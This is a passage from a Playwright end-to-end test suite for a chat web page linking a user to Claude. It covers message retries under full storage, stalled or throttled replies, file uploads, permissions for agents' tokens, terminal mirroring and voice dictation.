      if (n !== 1) throw new Error(`${text}: landed ${n} times`)
    }
    await c.close()
  })
  await check("storage full: a message stays in the box until the server has it, then lands once", async () => {
    // #245 (the audit of 1.2): at quota, Send cleared the box, no pending bubble showed, and
    // nothing reached the server
    const q = await ctx.newPage()
    q.on('pageerror', onError)
    await q.goto(base)
    await until(async () => await q.locator('#input').isEditable())
    await q.evaluate(() => { Storage.prototype.setItem = () => { throw new DOMException('full', 'QuotaExceededError') } })
    await q.fill('#input', 'sent with storage full')
    await q.click('#send')
    await until(() => messages().filter(m => m.text === 'sent with storage full').length === 1)
    await until(async () => (await q.inputValue('#input')) === '')
    await stopServer()
    await q.fill('#input', 'full and the server down')
    await q.click('#send')
    await sleep(1500)
    if ((await q.inputValue('#input')) !== 'full and the server down') throw new Error('the box was cleared before the server had it')
    if (!(await q.textContent('#net')).includes('storage is full')) throw new Error('no word on the full storage: ' + await q.textContent('#net'))
    startServer()
    await until(() => messages().filter(m => m.text === 'full and the server down').length === 1, 30000)
    await until(async () => (await q.inputValue('#input')) === '', 20000)
    await sleep(1500)
    for (const text of ['sent with storage full', 'full and the server down']) {
      const n = messages().filter(m => m.text === text).length
      if (n !== 1) throw new Error(`${text}: landed ${n} times`)
    }
    await q.close()
  })
  await check('a retry after a lost reply and 205 newer messages clears its pending bubble', async () => {
    // #264 (the audit of 1.2): the server logged it once and answered the retry, but the page
    // cleared an outbox item only from the newest 200 in the snapshot, so it stayed pending
    let lost = false
    await page.route('**/api/send', async (route: any) => {
      if (lost) return route.continue()
      lost = true
      await route.fetch()                                   // the server takes it,
      const file = join(home, 'state/chat/messages.jsonl')
      for (let i = 0; i < 205; i++) {
        appendFileSync(file, JSON.stringify({ id: `filler-${i}`, ts: Date.now() / 1000, from: 'claude', text: `filler ${i}` }) + '\n')
      }
      await route.abort('connectionreset')                  // and its reply is lost
    })
    await page.fill('#input', 'retried after a lost reply')
    await page.click('#send')
    await until(() => messages().filter(m => m.text === 'retried after a lost reply').length === 1)
    await until(async () => (await page.locator('.row.user.pending').count()) === 0, 30000)
    await page.unroute('**/api/send')
    const n = messages().filter(m => m.text === 'retried after a lost reply').length
    if (n !== 1) throw new Error(`landed ${n} times`)
  })
  await check("storage full: a 200 that doesn't name the message (a portal's page, an empty body) leaves it in the box and it is sent again", async () => {
    // #934 (the review of 1.90.24): any 200 cleared a held message's box, its only copy, though
    // nothing had reached the server
    // its own context with no service worker: WebKit's routing doesn't see a page's fetches
    // while one is registered
    const qc = await browser.newContext({ ...(ctxFor(device)), serviceWorkers: 'block' })
    const q = await qc.newPage()
    q.on('pageerror', onError)
    await q.goto(base + '#token=' + token)
    await until(async () => await q.locator('#input').isEditable())
    await q.evaluate(() => { Storage.prototype.setItem = () => { throw new DOMException('full', 'QuotaExceededError') } })
    const foreign = [{ body: '' }, { contentType: 'text/html', body: '<html>Welcome to the Wi-Fi</html>' },
      { contentType: 'application/json', body: JSON.stringify({ message: { cid: 'someone-else', text: 'not yours' } }) }]
    let n = 0
    await q.route('**/api/send', (route: any) => n < foreign.length ? route.fulfill({ status: 200, ...foreign[n++] }) : route.continue())
    try {
      const text = 'held through a captive portal'
      await q.fill('#input', text)
      await q.click('#send')
      for (let i = 1; i <= foreign.length; i++) {
        await until(() => n >= i, 30000)
        await sleep(200)
        if ((await q.inputValue('#input')) !== text) throw new Error(`the box was cleared by foreign 200 number ${i}`)
        if (messages().some(m => m.text === text)) throw new Error('reached the server through a foreign 200')
      }
      await until(() => messages().filter(m => m.text === text).length === 1, 20000)
      await until(async () => (await q.inputValue('#input')) === '')
      await sleep(1500)
      const rows = messages().filter(m => m.text === text)
      if (rows.length !== 1 || new Set(rows.map(m => m.cid)).size !== 1) throw new Error(`landed ${rows.length} times`)
    } finally { await qc.close() }
  })
  await check('a send whose reply body stalls after the headers is given up and sent again, and a later message still goes', async () => {
    // #935 (the review of 1.90.24): post() cleared its timer at the headers, so a body that never
    // came held flush, and every later send, until the page was reloaded. A proxy that answers
    // the first send's headers and one byte, then holds the line
    let stalled = 0
    const socks = new Set<{ c: Socket; up: Socket; held: boolean }>()
    const proxy = createServer(c => {
      const up = dial(PORT, '127.0.0.1'), s = { c, up, held: false }
      socks.add(s)
      c.on('data', d => {
        if (!s.held && !stalled && d.toString('latin1').startsWith('POST /api/send')) {
          stalled++; s.held = true
          c.write('HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 400\r\n\r\n{')
        }
        if (!s.held) up.write(d)
      })
      up.on('data', d => { if (!s.held) c.write(d) })
      for (const x of [c, up]) x.on('error', () => {}).on('close', () => { c.destroy(); up.destroy(); socks.delete(s) })
    })
    await new Promise<void>(r => proxy.listen(PORT + 8, '127.0.0.1', r))
    const p = await ctx.newPage()
    p.on('pageerror', onError)
    try {
      await p.goto(`http://localhost:${PORT + 8}/#token=${token}`)
      await until(async () => await p.locator('#input').isEditable())
      for (const text of ['its reply stalled', 'sent after the stall']) {
        await p.fill('#input', text)
        await p.click('#send')
        await until(() => stalled === 1)
      }
      // POST_MS (15 s), then the first backoff
      await until(() => ['its reply stalled', 'sent after the stall'].every(t => messages().some(m => m.text === t)), 25000)
      await until(async () => (await p.locator('.row.user.pending').count()) === 0)
      await sleep(1500)
      for (const text of ['its reply stalled', 'sent after the stall']) {
        const n = messages().filter(m => m.text === text).length
        if (n !== 1) throw new Error(`${text}: landed ${n} times`)
      }
    } finally {
      await p.close()
      for (const s of socks) { s.c.destroy(); s.up.destroy() }
      proxy.close()
    }
  })
  await check("a 429 from something in front of the chat is sent again by itself, and a 400 still shows as not sent", async () => {
    // #936 (the review of 1.90.24): every 4xx but 401 was a refusal, so a throttled send waited
    // for a tap on retry; uploads already took 408 and 429 as "try again later". No service
    // worker: WebKit's routing doesn't see a page's fetches while one is registered
    const tc = await browser.newContext({ ...(ctxFor(device)), serviceWorkers: 'block' })
    const t = await tc.newPage()
    t.on('pageerror', onError)
    try {
      await t.goto(base + '#token=' + token)
      await until(async () => await t.locator('#input').isEditable())
      let throttled = 0
      await t.route('**/api/send', (route: any) => throttled++ ? route.continue()
        : route.fulfill({ status: 429, headers: { 'Retry-After': '1' }, contentType: 'text/plain', body: 'slow down' }))
      await t.fill('#input', 'throttled once')
      await t.click('#send')
      await until(() => messages().filter(m => m.text === 'throttled once').length === 1)
      if (throttled !== 2) throw new Error(`sent ${throttled} times`)
      await until(async () => (await t.locator('.row.user.pending').count()) === 0)
      if (await t.locator('.row.user.failed').count()) throw new Error('marked not sent')
      await t.unroute('**/api/send')
      await t.route('**/api/send', (route: any) => route.fulfill({ status: 400, contentType: 'application/json', body: JSON.stringify({ error: 'bad request' }) }))
      await t.fill('#input', 'refused for good')
      await t.click('#send')
      const row = t.locator('.row.user.failed', { hasText: 'refused for good' })
      await until(async () => (await row.count()) === 1)
      if (!(await row.locator('.meta').textContent()).includes('Not sent: bad request')) throw new Error(await row.locator('.meta').textContent())
      await row.locator('.meta button', { hasText: 'Delete' }).click()
      await until(async () => (await t.locator('.row.user.failed').count()) === 0)
      await sleep(1000)
      if (messages().filter(m => m.text === 'throttled once').length !== 1) throw new Error('throttled once landed twice')
    } finally { await tc.close() }
  })
  await check('storage full: a send whose reply trickles in over more than 15 s still clears the box, sent once', async () => {
    // the review of #935: post() gave the whole reply body 15 s, so a link too slow to carry its
    // snapshot in that time aborted every reply, and a held message, cleared only by its reply,
    // stayed in the box for good. A proxy that relays each send's reply a twelfth every 1.5 s
    let sends = 0
    type Paced = { c: Socket; up: Socket; slow: boolean; buf: Buffer; pacer: ReturnType<typeof setInterval> | 0; upClosed?: boolean }
    const socks = new Set<Paced>()
    const proxy = createServer(c => {
      const up = dial(PORT, '127.0.0.1'), s: Paced = { c, up, slow: false, buf: Buffer.alloc(0), pacer: 0 }
      socks.add(s)
      c.on('data', d => {
        if (d.toString('latin1').startsWith('POST /api/send')) { sends++; s.slow = true }
        up.write(d)
      })
      up.on('data', d => {
        if (!s.slow) return c.write(d)
        s.buf = Buffer.concat([s.buf, d])
        if (s.pacer) return
        const cut = s.buf.indexOf('\r\n\r\n')
        if (cut < 0) return
        const length = Number(/content-length:\s*(\d+)/i.exec(s.buf.subarray(0, cut).toString('latin1'))![1])
        c.write(s.buf.subarray(0, cut + 4)); s.buf = s.buf.subarray(cut + 4)
        const piece = Math.ceil(length / 12)
        let left = length
        s.pacer = setInterval(() => {
          const n = Math.min(piece, left, s.buf.length)
          c.write(s.buf.subarray(0, n)); s.buf = s.buf.subarray(n); left -= n
          if (left <= 0) {
            clearInterval(s.pacer); s.pacer = 0; s.slow = false
            if (s.buf.length) c.write(s.buf)
            s.buf = Buffer.alloc(0)
            if (s.upClosed) c.end()
          }
        }, 1500)
      })
      // the server closes after each reply (HTTP/1.0): the client's side stays open until the
      // trickle has carried it all
      up.on('error', () => {}).on('close', () => { s.upClosed = true; if (!s.pacer) c.destroy() })
      c.on('error', () => {}).on('close', () => { clearInterval(s.pacer); up.destroy(); socks.delete(s) })
    })
    await new Promise<void>(r => proxy.listen(PORT + 9, '127.0.0.1', r))
    const p = await ctx.newPage()
    p.on('pageerror', onError)
    try {
      await p.goto(`http://localhost:${PORT + 9}/#token=${token}`)
      await until(async () => await p.locator('#input').isEditable())
      await p.evaluate(() => { Storage.prototype.setItem = () => { throw new DOMException('full', 'QuotaExceededError') } })
      const text = 'held over a slow link'
      await p.fill('#input', text)
      await p.click('#send')
      await until(() => messages().filter(m => m.text === text).length === 1)
      await sleep(2000)
      if ((await p.inputValue('#input')) !== text) throw new Error('the box was cleared before the reply came')
      await until(async () => (await p.inputValue('#input')) === '', 30000)   // 18 s of reply
      if (sends !== 1) throw new Error(`sent ${sends} times: the trickling reply was given up`)
      const n = messages().filter(m => m.text === text).length
      if (n !== 1) throw new Error(`landed ${n} times`)
    } finally {
      await p.close()
      for (const s of socks) { clearInterval(s.pacer); s.c.destroy(); s.up.destroy() }
      proxy.close()
    }
  })
  await check('a message over 6 h unread says it expired before Claude read it, never Delivered, and sends again', async () => {
    // #536 (the 2026-11-20 audit): the mod skipped it, and the page said "Delivered" for good
    listen(false)
    // #843: about a pair of screenshots, sent again without it: Claude got the words, no task
    const about = { task: 'fix-nav', n: 1, step: 1, round: 2 }
    appendFileSync(join(home, 'state/chat/messages.jsonl'), JSON.stringify({ id: 'old-1', ts: Date.now() / 1000 - 7 * 3600,
      from: 'user', text: 'run the backlog overnight', about }) + '\n')
    const row = page.locator('.row.user', { hasText: 'run the backlog overnight' })
    await until(async () => (await row.locator('.meta').textContent()).includes('Expired before Claude read it'))
    if ((await row.locator('.meta').textContent()).includes('Delivered')) throw new Error('says Delivered')
    await row.locator('.meta button', { hasText: 'Send again' }).click()
    await until(() => messages().filter(m => m.text === 'run the backlog overnight').length === 2)
    const again = messages().filter(m => m.text === 'run the backlog overnight').at(-1)
    if (Date.now() / 1000 - again.ts > 60) throw new Error('not sent as a new message')
    if (JSON.stringify(again.about) !== JSON.stringify(about)) throw new Error('about lost: ' + JSON.stringify(again.about))
    await until(async () => (await page.locator('.row.user', { hasText: 'run the backlog overnight' }).last().locator('.meta').textContent()).includes('Delivered'))
  })
  await check('once the copy it sent has landed, "send again" can be pressed again, and sends another (the #1408 review)', async () => {
    // the #1408 review (2026-11-25): a row's line kept while its words stay the same kept the
    // pressed button disabled too, until a reload
    const again = page.locator('.row.user', { hasText: 'run the backlog overnight' }).first().locator('.meta button', { hasText: 'Send again' })
    await until(async () => !(await again.isDisabled())).catch(() => { throw new Error('still disabled after the copy landed') })
    await again.click()
    await until(() => messages().filter(m => m.text === 'run the backlog overnight').length === 3)
    await until(async () => !(await again.isDisabled()))
  })
  await check('a refused message about a pair of screenshots, edited, is still about them (#843)', async () => {
    // #843: edit put the words and files back in the box but not what they were about. The pair
    // again, newest: the first one may have left the thread's newest 200 by now
    const shots = { task: 'fix-nav', n: 1, step: 1, round: 2, viewport: '390x844',
      base: { rev: '1a2b3c4d5e6f', image: true }, candidate: { rev: '9f8e7d6c5b4a', image: true } }
    appendFileSync(join(home, 'state/chat/messages.jsonl'), JSON.stringify({ id: 'shots-again', ts: Date.now() / 1000, from: 'claude',
      text: 'screenshots of fix-nav again.', shots }) + '\n')
    // its own row's button: #821's expired fix-old pair can sort after it in the thread
    const pair = page.locator('.row', { hasText: 'screenshots of fix-nav again.' }).locator('text=Reply about these')
    await until(async () => (await pair.count()) > 0)
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)  // as above (#1223)
    await pair.last().click()
    await until(async () => (await page.textContent('#about-text')) === 'Replying about fix-nav, step 1')
    await page.fill('#input', 'x'.repeat(8001))                    // past MAX_TEXT: refused
    await page.click('#send')
    const row = page.locator('.row.user.pending', { hasText: 'Not sent' })
    await until(async () => (await row.count()) === 1)
    if (!(await page.locator('#about').isHidden())) throw new Error('the box still said it before the edit')
    await row.locator('.meta button', { hasText: 'Edit' }).click()
    await until(async () => (await page.textContent('#about-text')) === 'Replying about fix-nav, step 1')
    await page.fill('#input', 'the logo is cut off')
    await page.click('#send')
    await until(() => { const r = messages().at(-1); return r && r.text === 'the logo is cut off' })
    const r = messages().at(-1)
    if (JSON.stringify(r.about) !== JSON.stringify({ task: 'fix-nav', n: 1, step: 1, round: 2 })) throw new Error(JSON.stringify(r.about))
  })
  await check('a refused message edited after typing a new one: both are in the box, nothing lost', async () => {
    // #958 (the 2026-11-21 audit): edit put the refused words in the box over what was typed since
    await page.fill('#input', 'y'.repeat(8001))                    // past MAX_TEXT: refused
    await page.click('#send')
    const row = page.locator('.row.user.pending', { hasText: 'Not sent' })
    await until(async () => (await row.count()) === 1)
    await page.fill('#input', 'and the footer too')
    await row.locator('.meta button', { hasText: 'Edit' }).click()
    await until(async () => (await row.count()) === 0)
    const box = await page.inputValue('#input')
    if (box !== 'y'.repeat(8001) + '\n\nand the footer too') throw new Error('the box holds ' + JSON.stringify(box.slice(-40)))
    if (await page.evaluate(() => localStorage.getItem('wb-chat-draft')) !== JSON.stringify(box)) throw new Error('the saved draft differs')
    await page.fill('#input', '')
  })
  await check('a photo attached, the page reloaded before sending: the chip is back, nothing uploaded twice; one message with one path reaches Claude', async () => {
    // #623, the owner (2026-11-20): never a file uploaded twice by a refresh
    const puts = []
    const count = (r: any) => { if (r.method() === 'PUT' && r.url().includes('/api/upload/')) puts.push(r.url()) }
    page.on('request', count)
    const png = readFileSync(join(ROOT, 'workbench/chat_static/icon-192.png'))
    const uploads = () => existsSync(join(home, 'state/chat/uploads')) ? readdirSync(join(home, 'state/chat/uploads')) : []
    const before = uploads().length
    await page.setInputFiles('#pick', { name: 'photo.png', mimeType: 'image/png', buffer: png })
    await until(async () => (await page.locator('#tray .att.done').count()) === 1)
    await page.fill('#input', 'what is this?')
    await page.reload()
    await until(async () => (await page.locator('#tray .att.done').count()) === 1)
    await until(() => page.$eval('#tray .face', (i: HTMLImageElement) => i.complete && i.naturalWidth > 0))
    if ((await page.inputValue('#input')) !== 'what is this?') throw new Error('the words were lost')
    if (await page.evaluate(() => document.documentElement.scrollWidth > innerWidth)) throw new Error('the page scrolls sideways')
    await sleep(1000)
    if (puts.length !== 1 || uploads().length !== before + 1) throw new Error(`uploaded ${puts.length} times, ${uploads().length - before} stored`)
    await page.click('#send')
    await until(() => messages().some(m => m.files))
    await until(async () => (await page.locator('#tray').isHidden()))
    await sleep(1000)
    const sent = messages().filter(m => m.files)
    if (sent.length !== 1 || sent[0].text !== 'what is this?' || sent[0].files.length !== 1) throw new Error(JSON.stringify(sent))
    const got = wb('chat', 'pending').trim().split('\n').map(l => JSON.parse(l)).filter(m => m.files)  // what the mod delivers
    if (got.length !== 1 || got[0].files.length !== 1) throw new Error('Claude gets ' + JSON.stringify(got))
    if (!readFileSync(got[0].files[0].path).equals(png)) throw new Error('not the bytes sent')
    if (puts.length !== 1) throw new Error(`uploaded ${puts.length} times`)
    page.off('request', count)
    await until(() => page.$eval('.row.user .files .pic img', (i: HTMLImageElement) => i.complete && i.naturalWidth > 0))
    await page.click('.row.user .files .pic')
    await until(async () => (await page.locator('.viewer img').count()) === 1)
    await page.click('.viewer')
    await until(async () => (await page.locator('.viewer').count()) === 0)
  })
  await check("the thread's photos are fetched as they scroll near the view, not all at each load", async () => {
    // #754 (the 2026-11-21 audit, finding 101): every photo in the last 200 messages was fetched
    // whole, uncached, on every load, to fill 132-pixel thumbnails. And not for the frames the
    // thread saved at the last visit shows one near its end, before the server's newer messages
    // put it far above: CI (2026-11-24) saw that fetch from the load that first showed the fillers
    const now = Date.now() / 1000
    for (let i = 0; i < 60; i++) appendFileSync(join(home, 'state/chat/messages.jsonl'), JSON.stringify({ id: `fill-${i}`,
      ts: now + i / 100, from: 'claude', text: `filler reply ${i}\n\n` + 'a line of words to make it tall\n'.repeat(4) }) + '\n')
    const gets = []
    const count = (r: any) => { if (r.url().includes('/api/file/')) gets.push(r.url()) }
    page.on('request', count)
    // the server's thread held back, so the saved one is on screen for many frames, not one or none
    const hold = (on: boolean) => page.evaluate((on: boolean) => on ? sessionStorage.setItem('e2e-hold', '1') : sessionStorage.removeItem('e2e-hold'), on)
    await hold(true)
    try {
      await page.reload()  // rows written behind the server's back: a load shows them (and keeps them)
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('filler reply 59'))
      await hold(false)
      await sleep(1500)
      if (gets.length) throw new Error(`fetched ${gets.length} photo(s) the saved thread showed, far above the view in the server's`)
      await page.reload()
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('filler reply 59'))
      await sleep(1500)
      if (gets.length) throw new Error(`fetched ${gets.length} photo(s) far above the view`)
      await page.$eval('.row.user .files', (f: Element) => f.scrollIntoView())
      await until(() => gets.length === 1)
      await until(() => page.$eval('.row.user .files .pic img', (i: HTMLImageElement) => i.complete && i.naturalWidth > 0))
    } finally { page.off('request', count); await hold(false) }
  })
  await check('a file over the limit is refused on its chip, and ✕ drops it', async () => {
    writeFileSync(env.WB_CHAT_CONFIG, JSON.stringify({ upload_mb: 0.001 }))
    try {
      await page.setInputFiles('#pick', { name: 'big.txt', mimeType: 'text/plain', buffer: Buffer.alloc(4096, 97) })
      await until(async () => ((await page.locator('#tray .att.refused').textContent()) || '').includes('too big: 4 KB, the limit is 1 KB'))
      if (!(await page.locator('#send').isDisabled())) throw new Error('Send is on with nothing to send')
      await page.click('#tray .att .x')
      await until(async () => await page.locator('#tray').isHidden())
    } finally { writeFileSync(env.WB_CHAT_CONFIG, '{}') }
  })
  await check('photos picked and removed let go of their previews: no blob URL outlives its chip', async () => {
    // #746 (Codex's audit of 1.90.6, finding 17): four picked and removed, four Blob URLs made,
    // none revoked, each holding a full-size photo until the page closed
    const p = await ctx.newPage()
    await p.addInitScript(() => {
      window.live = new Set()
      const make = URL.createObjectURL, drop = URL.revokeObjectURL
      URL.createObjectURL = (b: Blob | MediaSource) => { const u = make(b); if (b instanceof File) window.live.add(u); return u }  // a picked file's, not the thread's
      URL.revokeObjectURL = (u: string) => { window.live.delete(u); drop(u) }
    })
    try {
      await p.goto(base)
      await until(async () => (await p.textContent('#presence-text')).length > 0)
      const png = readFileSync(join(ROOT, 'workbench/chat_static/icon-192.png'))
      for (let i = 0; i < 4; i++) {
        await p.setInputFiles('#pick', { name: `p${i}.png`, mimeType: 'image/png', buffer: Buffer.concat([png, Buffer.from([i])]) })
        await until(() => p.$eval('#tray .face', (img: HTMLImageElement) => img.complete && img.naturalWidth > 0))
        await p.click('#tray .att .x')
        await until(async () => await p.locator('#tray').isHidden())
      }
      await until(async () => (await p.evaluate(() => window.live.size)) === 0)
    } finally { await p.close() }
  })
  await check('a disk that refuses for good shows its reason on the chip, and a server failure stops after three tries', async () => {
    // #742 (the 2026-11-21 audit): a full disk or a name it can't save answered 500 or 507 to
    // every try, and the page re-sent the whole file forever, saying only "waiting for the connection"
    const puts = []
    const count = (r: any) => { if (r.method() === 'PUT' && r.url().includes('/api/upload/')) puts.push(r.url()) }
    page.on('request', count)
    const root = join(home, 'state/chat/uploads')
    mkdirSync(root, { recursive: true })
    chmodSync(root, 0o500)  // EACCES: a refusal another try can't fix, so `final`
    try {
      await page.setInputFiles('#pick', { name: 'full.txt', mimeType: 'text/plain', buffer: Buffer.from('full') })
      await until(async () => ((await page.locator('#tray .att.refused').textContent()) || '').includes('not saved: Permission denied'))
      await sleep(2000)
      if (puts.length !== 1) throw new Error(`a final refusal was sent ${puts.length} times`)
      await page.click('#tray .att .x')
      await until(async () => await page.locator('#tray').isHidden())
    } finally { chmodSync(root, 0o700); page.off('request', count) }
    if (engine === 'webkit') return  // its routing doesn't see an XHR's PUT; Chromium checks the rest
    const flaky = []
    await page.route('**/api/upload/*', (route: any) => {
      if (route.request().method() !== 'PUT') return route.continue()
      flaky.push(route.request().url())
      return route.fulfill({ status: 500, contentType: 'application/json', body: JSON.stringify({ error: 'not saved: Input/output error' }) })
    })
    try {
      await page.setInputFiles('#pick', { name: 'flaky.txt', mimeType: 'text/plain', buffer: Buffer.from('flaky') })
      await until(async () => ((await page.locator('#tray .att.refused').textContent()) || '').includes('Input/output error'), 30000)
      await sleep(2500)
      if (flaky.length !== 3) throw new Error(`sent ${flaky.length} times`)
      await page.click('#tray .att .x')
      await until(async () => await page.locator('#tray').isHidden())
    } finally { await page.unroute('**/api/upload/*') }
  })
  await check('an upload check that never answers is given up after POST_MS and tried again: its message and a plain one after it both land (#1390)', async () => {
    // #1390: the GET that asks whether the computer has a file had no deadline, so one that never
    // answered held pump and flush, and every later message sat at Sending… until a reload. Hung
    // by the page's own fetch (WebKit routes none once the worker is registered), as a dead line
    // hangs: until its signal aborts it
    await page.evaluate(() => {
      window._fetch = window.fetch; window._checks = 0
      window.fetch = (u, o = {}) => {
        if (!(/\/api\/upload\//.test(String(u)) && (o.method || 'GET') === 'GET' && !window._checks++)) return window._fetch(u, o)
        return new Promise((_, rej) => o.signal && o.signal.addEventListener('abort', () => rej(new DOMException('aborted', 'AbortError'))))
      }
    })
    try {
      await page.setInputFiles('#pick', { name: 'hung.txt', mimeType: 'text/plain', buffer: Buffer.from('hung') })
      await until(async () => await page.evaluate(() => window._checks) === 1)
      await page.fill('#input', 'its file was checked on a dead line')
      await page.click('#send')
      await page.fill('#input', 'and a plain one after it')
      await page.click('#send')
      await until(() => messages().some(m => m.text === 'and a plain one after it'), 60000)
      await until(() => messages().some(m => m.text === 'its file was checked on a dead line'), 30000)
      const sent = messages().filter(m => m.text === 'its file was checked on a dead line')
      if (sent.length !== 1 || !sent[0].files || sent[0].files.length !== 1) throw new Error(JSON.stringify(sent))
      await until(async () => (await page.locator('.row.user.pending').count()) === 0)
    } finally { await page.evaluate(() => { window.fetch = window._fetch }) }
  })
  await check("another agent's message shows with its name, and Claude's reply to it, named and never counted unread, comes back through /api/wait (#1042, #1128)", async () => {
    const agent = wb('chat', 'token', 'add', `e2e-${engine}`).trim()
    const api = (path: string, body?: object): Promise<[number, any]> => fetch(base + path.slice(1), { method: body ? 'POST' : 'GET',
      headers: { Authorization: `Bearer ${agent}`, ...(body ? { 'Content-Type': 'application/json' } : {}) },
      body: body ? JSON.stringify(body) : undefined }).then(async r => [r.status, await r.json()])
    const [code, sent] = await api('/api/send', { text: 'review the parser change' })
    if (code !== 200 || sent.message.role !== 'agent') throw new Error(`send: ${code} ${JSON.stringify(sent)}`)
    const row = page.locator('.row.agent').last()
    await until(async () => (await row.locator('.bubble').textContent()) === 'review the parser change')
    await until(async () => (await row.locator('.meta .agent-name').textContent()) === `e2e-${engine}`)
    if ((await row.locator('.meta').textContent()).includes('Send again')) throw new Error('offered to the user to send')
    wb('chat', 'reply', '--to', sent.message.id, '--text', 'Reviewed: two nits.')
    const [, got] = await api(`/api/wait?after=${sent.message.id}&timeout=5`)
    if (got.replies.map((r: any) => r.text).join() !== 'Reviewed: two nits.') throw new Error(JSON.stringify(got))
    if ((await api('/api/settings', { key: 'coding', value: 'ask' }))[0] !== 403) throw new Error('an agent changed the settings')
    // its view is its own conversation: none of the user's messages, no settings
    const [, st] = await api('/api/state')
    if (st.push || st.spend) throw new Error('an agent read the user\'s state: ' + Object.keys(st))
    if (st.messages.some((m: any) => m.from === 'user')) throw new Error('an agent read the user\'s messages')
    // #1128: Claude's reply to the agent alone read as one to the user, and counted in the tab's
    // unread while the page was hidden; it names the agent, and only a reply to the user counts
    const reply = page.locator('.row.claude').last()
    await until(async () => (await reply.locator('.bubble').textContent()).includes('Reviewed: two nits.'))
    if ((await reply.locator('.meta').textContent()).indexOf(`The driver to e2e-${engine} · `) !== 0
        || !(await reply.getAttribute('class')).includes('to-agent')) throw new Error(await reply.locator('.meta').textContent())
    await page.evaluate(() => Object.defineProperty(document, 'hidden', { value: true, configurable: true }))
    try {
      wb('chat', 'reply', '--to', sent.message.id, '--text', 'One more nit.')
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('One more nit.'))
      if (await page.title() !== 'Chat · Workbench') throw new Error('counted unread: ' + await page.title())
      wb('chat', 'reply', '--to', 'user', '--text', 'The agent has its review.')
      await until(async () => await page.title() === '(1) Chat · Workbench')
      if ((await page.locator('.row.claude .meta').last().textContent()).includes(' to ')) throw new Error('the user\'s reply named an addressee')
    } finally {
      await page.evaluate(() => { delete (document as any).hidden; document.dispatchEvent(new Event('visibilitychange')) })
    }
    await until(async () => await page.title() === 'Chat · Workbench')
  })
  await check("with the mirror on, a turn's answer from the terminal shows folded under its first line, never counted unread (#1706)", async () => {
    const conf = env.WB_CHAT_CONFIG, was = existsSync(conf) ? readFileSync(conf, 'utf8') : ''
    writeFileSync(conf, JSON.stringify({ ...(was ? JSON.parse(was) : {}), mirror: true }))  // the user's switch (wb chat mirror on)
    await page.evaluate(() => Object.defineProperty(document, 'hidden', { value: true, configurable: true }))
    try {
      const at = statSync(join(home, 'state/chat/messages.jsonl')).size
      const out = wb('chat', 'mirror', '--text=Refactored the router.\nTwo files changed; tests pass.', '--after', String(at),
        '--turn', `t-${engine}`, '--driver', 'claude')
      if (!out.startsWith('mirrored ')) throw new Error(out)
      const row = page.locator('.row.claude.mirrored').last()
      await until(async () => (await row.locator('summary').textContent()) === 'In the terminalRefactored the router.')
      if (await row.locator('details.mirror').getAttribute('open') !== null) throw new Error('shown unfolded')
      if (await row.locator('.bubble').isVisible()) throw new Error('its text shows folded')
      if (await page.title() !== 'Chat · Workbench') throw new Error('counted unread: ' + await page.title())
      await row.locator('summary').click()
      await until(async () => (await row.locator('.bubble').textContent()).includes('Two files changed; tests pass.'))
      // the same turn again (the host's retry): once
      if (wb('chat', 'mirror', '--text=Refactored the router.', '--after', String(at), '--turn', `t-${engine}`).trim() !== 'replied')
        throw new Error('mirrored twice')
    } finally {
      await page.evaluate(() => { delete (document as any).hidden; document.dispatchEvent(new Event('visibilitychange')) })
      writeFileSync(conf, was || '{}')
    }
  })
  await check("the mic shows only with a listener; a clip recorded, or a voice memo picked over plain http, comes back as words in the box and nothing is sent; one that meets a busy GPU or a proxy's 502 waits (#1203)", async () => {
    if (await page.locator('#mic').isVisible()) throw new Error('a mic with no listener')
    writeFileSync(env.WB_AUDIO, JSON.stringify({ ear: { kind: 'listen', gpu: false, command: 'sh -c "echo Run the tests again." sh {in}' } }))
    const sent = messages().length
    const uploads = () => existsSync(join(home, 'state/chat/uploads')) ? readdirSync(join(home, 'state/chat/uploads')) : []
    const before = new Set(uploads())
    const p = await ctx.newPage(), q = await ctx.newPage()
    // a stand-in microphone and recorder: Playwright's browsers have no microphone to grant
    const recorder = () => {
      Object.defineProperty(navigator, 'mediaDevices', { configurable: true, value: { getUserMedia: async () => ({ getTracks: () => [{ stop() {} }] }) } })
      ;(window as any).MediaRecorder = class {
        [k: string]: any
        static isTypeSupported(t: string) { return t === 'audio/webm' }
        constructor(stream: unknown, o?: { mimeType?: string }) { this.mimeType = (o && o.mimeType) || '' }
        start() {}
        stop() { this.ondataavailable({ data: new Blob(['\x1aE\xdf\xa3 a recorded clip'], { type: this.mimeType }) }); this.onstop() }
      }
    }
    const say = async (pg: any) => {  // a tap to record, a tap to stop
      await pg.click('#mic')
      await until(async () => await pg.getAttribute('#mic', 'aria-label') === 'Stop recording')
      await pg.click('#mic')
    }
    const waiting = (pg: any) => pg.evaluate(() => JSON.parse(localStorage.getItem('wb-chat-dictate') || '[]').length)
    await p.addInitScript(recorder)
    await q.addInitScript(() => Object.defineProperty(window, 'isSecureContext', { get: () => false, configurable: true }))
    try {
      await p.goto(base)
      await until(async () => await p.locator('#mic').isVisible())
      await p.fill('#input', 'Then')
      await p.click('#mic')
      if (!(await p.getAttribute('#mic', 'class')).includes('rec') || await p.getAttribute('#mic', 'aria-label') !== 'Stop recording') throw new Error('not recording')
      await p.click('#mic')
      await until(async () => (await p.inputValue('#input')) === 'Then Run the tests again.')
      await until(async () => !(await p.getAttribute('#mic', 'class')).includes('busy'))
      const fresh = uploads().filter(u => !before.has(u))
      if (fresh.length !== 1 || !existsSync(join(home, 'state/chat/uploads', fresh[0], '.transcript.txt'))) throw new Error('stored: ' + fresh)
      if (!readdirSync(join(home, 'state/chat/uploads', fresh[0])).some(n => n.endsWith('.webm'))) throw new Error('not saved as webm')
      if (await p.evaluate(() => document.documentElement.scrollWidth > innerWidth)) throw new Error('the page scrolls sideways')
      await p.fill('#input', '')
      // a GPU listener while a task holds the GPU: the server says 409 at once, and the clip is
      // kept until the GPU is free. A 409 dropped it, for the user to say again (#1203)
      writeFileSync(env.WB_AUDIO, JSON.stringify({ ear: { kind: 'listen', command: 'sh -c "echo Run the tests again." sh {in}' } }))
      const task = spawn('python3', ['-c', 'import sys\nsys.path.insert(0, sys.argv[1])\nfrom workbench import models\n'
        + "with models.GpuLease(None, 't-busy', lambda *_: None):\n    print('held', flush=True)\n    sys.stdin.read()\n", ROOT],
